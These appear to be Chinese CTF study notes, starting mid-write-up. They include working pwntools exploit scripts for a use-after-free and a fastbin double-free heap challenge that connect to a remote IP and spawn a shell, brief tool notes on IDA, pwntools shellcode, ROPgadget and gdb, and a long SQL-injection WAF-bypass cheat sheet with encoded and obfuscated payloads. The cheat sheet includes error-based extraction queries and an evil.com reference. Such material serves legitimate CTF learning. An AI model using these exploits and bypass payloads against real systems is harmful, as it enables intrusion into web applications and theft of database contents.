如果a的值是Flag就返回sh 这里a一开始就申请了内存 并且给a赋值了Flag 但是free之后没有置空 释放后在fastbin里面，如果再申请一个0x68大小的chunk就可以把a申请回来，这时候再写入数据就可以修改a的值
exp:

```python
from pwn import *

io = remote("1.95.36.136", 2082)

io.sendlineafter(b"Choice!\n",b'5')
io.sendlineafter(b"size :\n",b"104")
io.sendlineafter(b"Content : \n",b"Flag")

io.interactive()
```

# heap double free

题目

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  int v3; // ebx
  int Choice; // [rsp+4h] [rbp-7Ch] BYREF
  int ID; // [rsp+8h] [rbp-78h] BYREF
  int size; // [rsp+Ch] [rbp-74h] BYREF
  char *ptr[10]; // [rsp+10h] [rbp-70h] BYREF
  unsigned __int64 v8; // [rsp+68h] [rbp-18h]

  v8 = __readfsqword(0x28u);
  init();
  globals1[0] = 0;
  globals1[2] = 113;
  memset(ptr, 0, sizeof(ptr));
  while ( 1 )
  {
    while ( 1 )
    {
      Menu();
      printf("root@ubuntu:~/Desktop$ ");
      __isoc99_scanf("%d", &Choice);
      ID %= 10;
      if ( Choice != 1 )
        break;
      puts("please input id and size :");
      __isoc99_scanf("%d", &ID);
      __isoc99_scanf("%d%*c", &size);
      v3 = ID;
      ptr[v3] = (char *)malloc(size);
      puts("please input contet:");
      gets(ptr[ID]);
    }
    if ( Choice == 2 )
    {
      puts("please input id :");
      __isoc99_scanf("%d", &ID);
      free(ptr[ID]);
    }
    else if ( Choice == 3 )
    {
      puts("please input id :");
      __isoc99_scanf("%d", &ID);
      puts(ptr[ID]);
    }
    else
    {
      if ( globals1[4] != 257 )
      {
        printf("exit!");
        exit(0);
      }
      puts("your are got it!");
      system("/bin/sh");
    }
  }
}
```

还是一个菜单选项，第一个选项就是分配一个chunk，然后向里面写入数据，第二选项释放chunk 第三个打印，最后退出
先把这些功能封装一下

```python
from pwn import *

io = process("./heap_Double_Free")
def add(index,size,payload):
    io.recvuntil(b"/Desktop$ \n")
    io.sendline(b"1")
    io.sendlineafter(b"size :\n",str(index).encode())
    io.sendline(str(size).encode())
    io.sendlineafter(b"contet:\n",payload)

def free(index):
    io.recvuntil(b"Desktop$ \n")
    io.sendline(b"2")
    io.sendlineafter(b"id :\n",str(index).encode())

def put(index):
    io.recvuntil(b"Desktop$ \n")
    io.sendline(b"3")
    io.sendlineafter(b"id :\n",str(index).encode())
```

接着分析一下这个题目，因为在free的时候没有把指针置为0，所以会造成doublefree漏洞，可以让我们修改fd指针，从而修改我们想要的值，也就是globals1[4] 思路就是把一块chunk free两次，那这个chunk就又会在fastbin中又会在使用。

![](./images/26.webp)

如果先free chunk0 然后free chunk1 最后再free一次chunk0 fastbin里的结构就会变成这样
然后malloc出来就会把第一个chunk0拿出来，但是还有一个chunk0在fastbin中
chunk的结构如下

```scheme
[ prev_size ]  (仅在 large bin 中存在)
[ size      ]  (chunk 头部，存储 chunk 大小)
[ fd        ]  (fastbin 头部存储的指针，指向下一个 fastbin chunk)
[ data      ]  (用户数据区，从这里开始写数据)
```

那在修改了一个chunk0中的值，在fastbin中的fd指针就会改变
如果再申请一个内存就会申请chunk0 然后把值改成指定地址，就修改了fd指针

![](./images/27.webp)

最后就申请前面两个chunk然后最后把指定地址的chunk拿过来，把值修改成0x101
最后修改globals地址但是可以修改index为4的值是因为，fd指向的是chunk头，chunk data都是从[chunk head]+sizeof(chunk head)处开始的

```python
from pwn import *

io = remote("1.95.36.136", 2060)
def add(id,size,context):
 io.sendlineafter(b'root@ubuntu:~/Desktop$ ',b'1')
 io.sendlineafter(b':\n',str(id))
 io.sendline(str(size))
 io.sendlineafter(b':\n',context)
def free(id):
 io.sendlineafter(b'root@ubuntu:~/Desktop$ ',b'2')
 io.sendlineafter(b'id :\n',str(id))
def get_shell():
    io.recvuntil("root@ubuntu:~/Desktop$ ")
    io.sendline(b"4")

add(0,0x68,b'a')#0
add(1,0x68,b'a')#1
add(2,0x68,b'a')#2

free(0)
free(1)
free(0)

add(3,0x68,p64(0x6010A0))
add(4,0x68,b'a')
add(5,0x68,b'a')
add(6,0x68,p64(0x101))

get_shell()
io.interactive()
```

---

# ida

tab或者f5反编译
shift + f12显示所有的字符串

# pwntool

有用到字符串前面要加上b
payload中写入地址要先用p32或者p64转一下 对应的解包函数是u32 用 hex解包的数据就是得到原来的内存
生成shellcode 32位： shellcode = shellcraft.sh() 要再用asm函数转成机器码 64位 shellcraft.amd64.sh() 用64的shellcode要加上context.update(os=’linux’, arch=’amd64’)
shellcode.ljust/rjust(padding,’a’) 从左边/右边开始输入junk数据 填充到padding个数据

sendlineafter 两个参数，第一个是读到哪里，后面一个是这个地方的输入的值
ELF是 **Pwntools** 提供的一个用于解析 **ELF（二进制可执行文件）** 的函数，它会返回一个 `ELF` 类的对象，允许你访问该 ELF 文件的各种信息，如**符号表、PLT 表、GOT 表、段地址等**。
动态库的地址用 libc = ELF() 函数在libc中的偏移地址是`libc.symbols['puts']` `ELF.search()` 方法用于在 ELF 文件的二进制数据中**搜索特定的字节序列**。
`next()` 用于获取搜索结果中的**第一个匹配项**。`bin_sh = next(libc.search(b"/bin/sh")) # 在 libc 中查找 "/bin/sh" 字符串`
p64是把整数转换成64位字符串 不能转16进制字符串 （将整数转换为 64 位（8 字节）小端序的二进制格式）
str().encode()也能用于把整数转换成字节 encode的作用是在前边加上一个b

# ROPgadget

基本用法

```bash
ROPgadget --binary <binary> --only "pop|ret"
```

`pop` 是 **从栈中取出数据并存入寄存器** 的指令
`ret`从栈顶（`rsp` 指向的地址）取出一个值，并跳转到该地址执行
用`--string`参数查找特定字符的地址比如`'/bin/sh'`

# gdb

在 GDB 中，`cyclic` 是一个调试工具，用于生成和识别循环模式（cyclic pattern），通常用于缓冲区溢出（buffer overflow）攻击的调试和漏洞分析。
 cyclic 200 这将生成一个200个字节的模式 分析崩溃地址 `cyclic -l 0x61616161`会返回相应的模式偏移位置，帮助你识别溢出发生的位置

用x $rbp 可以看到rbp的长度 选取后8位
info registers查看寄存器的值
attach pid 调制指定进程

# ldd

ldd + 文件名 可以看到用的动态库

## 随记

### SQL注入绕过速查表

#### 过滤and or

```llvm
or     ——>    ||
and     ——>    &&
xor	——>	|
not	——>	!

十六进制绕过
or ——> o\x72

大小写绕过
Or
aNd

双写绕过
oorr
anandd

urlencode，ascii(char)，hex，unicode编码绕过
    一些unicode编码举例：
    单引号：'
    %u0027 %u02b9 %u02bc
    %u02c8 %u2032
    %uff07 %c0%27
    %c0%a7 %e0%80%a7

关键字内联注释尝试绕所有
/*!or*/
/*!and*/
```

#### 左括号过滤

```perl
urlencode，ascii(char)，hex，unicode编码绕过
%u0028 %uff08
%c0%28 %c0%a8
%e0%80%a8
```

#### 右括号过滤

```perl
urlencode，ascii(char)，hex，unicode编码绕过
%u0029 %uff09
%c0%29 %c0%a9
%e0%80%a9
```

#### 过滤union\select

```pgsql
逻辑绕过
例：
过滤代码 union select user,password from users
绕过方式 1 && (select user from users where userid=1)='admin'

十六进制字符绕过
select ——> selec\x74
union——>unio\x6e

大小写绕过
SelEct

双写绕过
selselectect
uniunionon

urlencode，ascii(char)，hex，unicode编码绕过

关键字内联绕所有
/*!union*/
/*!select*/
```

#### 过滤空格

```llvm
用Tab代替空格%20 %09 %0a %0b %0c %0d %a0 /**/()
绕过空格注释符绕过//--%20/**/#--+-- -;%00;

空白字符绕过SQLite3  ——     0A,0D,0c,09,20
MYSQL
	09,0A,0B,0B,0D,A0,20
PosgressSQL
	0A,0D,0C,09,20
Oracle_11g
	00,0A,0D,0C,09,20
MSSQL
	01,02,03,04,05,06,07,08,09,0A,0B,0C,0D,0E,OF,10,11,12,13,14,15,16,17,18,19,1A,1B,1C,1D,1E,1F,20
特殊符号绕过
	`  +  ！
等科学计数法绕过
	例：
	select user,password from users where user_id0e1union select 1,2
unicode编码
    %u0020 %uff00
    %c0%20 %c0%a0 %e0%80%a0
```

#### 过滤=

```csharp
?id=1' or 1 like 1#可以绕过对 = > 等过滤
or '1' IN ('1234')#可以替代=
```

#### 过滤比较符<>

```apache
select*fromuserswhereid=1and ascii(substr(database(),0,1))>64

select*fromuserswhereid=1and greatest(ascii(substr(database(),0,1)),64)=64
```

#### 过滤where

```n1ql
逻辑绕过
过滤代码 1 && (select user from users where user_id = 1) = 'admin'
绕过方式 1 && (select user from users limit 1) = 'admin'
```

#### 过滤limit

```pgsql
逻辑绕过
过滤代码 1 && (select user from users limit 1) = 'admin'
绕过方式 1 && (select user from users group by user_id having user_id = 1) = 'admin'#user_id聚合中user_id为1的user为admin
```

#### 过滤group by

```n1ql
逻辑绕过
过滤代码 1 && (select user from users group by user_id having user_id = 1) = 'admin'
绕过方式 1 && (select substr(group_concat(user_id),1,1) user from users ) = 1
```

#### 过滤select

```n1ql
逻辑绕过
过滤代码 1 && (select substr(group_concat(user_id),1,1) user from users ) = 1
绕过方式 1 && substr(user,1,1) = 'a'
```

#### 过滤’(单引号)

```sas
逻辑绕过
waf = 'and|or|union|where|limit|group by|select|\''
过滤代码 1 && substr(user,1,1) = 'a'
绕过方式 1 && user_id is not null1 && substr(user,1,1) = 0x611 && substr(user,1,1) = unhex(61)

宽字节绕过
%bf%27 %df%27 %aa%27
```

#### 过滤逗号

```scss
在使用盲注的时候，需要使用到substr(),mid(),limit。这些子句方法都需要使用到逗号。对于substr()和mid()这两个方法可以使用from to的方式来解决：
selectsubstr(database(0from1for1);selectmid(database(0from1for1);

对于limit可以使用offset来绕过：

select*fromnews limit0,1# 等价于下面这条SQL语句select*fromnews limit1offset0
```

#### 过滤hex

```pgsql
逻辑绕过
过滤代码 1 && substr(user,1,1) = unhex(61)
绕过方式 1 && substr(user,1,1) = lower(conv(11,10,16)) #十进制的11转化为十六进制，并小写。
```

#### 过滤substr

```pgsql
逻辑绕过

过滤代码 1 && substr(user,1,1) = lower(conv(11,10,16))
绕过方式 1 && lpad(user(),1,1) in 'r'
```

#### 编码绕过

利用urlencode，ascii(char)，hex，unicode等编码绕过

```llvm
or 1=1即%6f%72%20%31%3d%31，而Test也可以为CHAR(101)+CHAR(97)+CHAR(115)+CHAR(116)。

十六进制编码
SELECT(extractvalue(0x3C613E61646D696E3C2F613E,0x2f61))

双重编码绕过
?id=1%252f%252a*/UNION%252f%252a /SELECT%252f%252a*/1,2,password%252f%252a*/FROM%252f%252a*/Users--+
```

#### 等价函数或变量

```pgsql
hex()、bin() ==> ascii()

sleep() ==>benchmark()

concat_ws()==>group_concat()

mid()、substr() ==> substring()

@@user ==> user()

@@datadir ==> datadir()

举例：substring()和substr()无法使用时：?id=1 and ascii(lower(mid((select pwd from users limit 1,1),1,1)))=74

或者：
substr((select 'password'),1,1) = 0x70
strcmp(left('password',1), 0x69) = 1
strcmp(left('password',1), 0x70) = 0
strcmp(left('password',1), 0x71) = -1
```

#### 生僻函数

```less
MySQL/PostgreSQL支持XML函数：Select UpdateXML(‘<script x=_></script> ’,’/script/@x/’,’src=//evil.com’);

?id=1 and 1=(updatexml(1,concat(0x3a,(select user())),1))

SELECT xmlelement(name img,xmlattributes(1as src,'a\l\x65rt(1)'as \117n\x65rror));　//postgresql

?id=1 and extractvalue(1, concat(0x5c, (select table_name from information_schema.tables limit 1)));

and 1=(updatexml(1,concat(0x5c,(select user()),0x5c),1))

and extractvalue(1, concat(0x5c, (select user()),0x5c))
```

#### \N绕过

\N相当于NULL字符

```apache
select * from users where id=8E0union select 1,2,3,4,5,6,7,8,9,0
select * from users where id=8.0union select 1,2,3,4,5,6,7,8,9,0
select * from users where id=\Nunion select 1,2,3,4,5,6,7,8,9,0
```

#### PCRE绕过

```gauss
PHP 的 pcre.backtrack_limit 限制利用
union/*aaaaaaaxN*/select
```
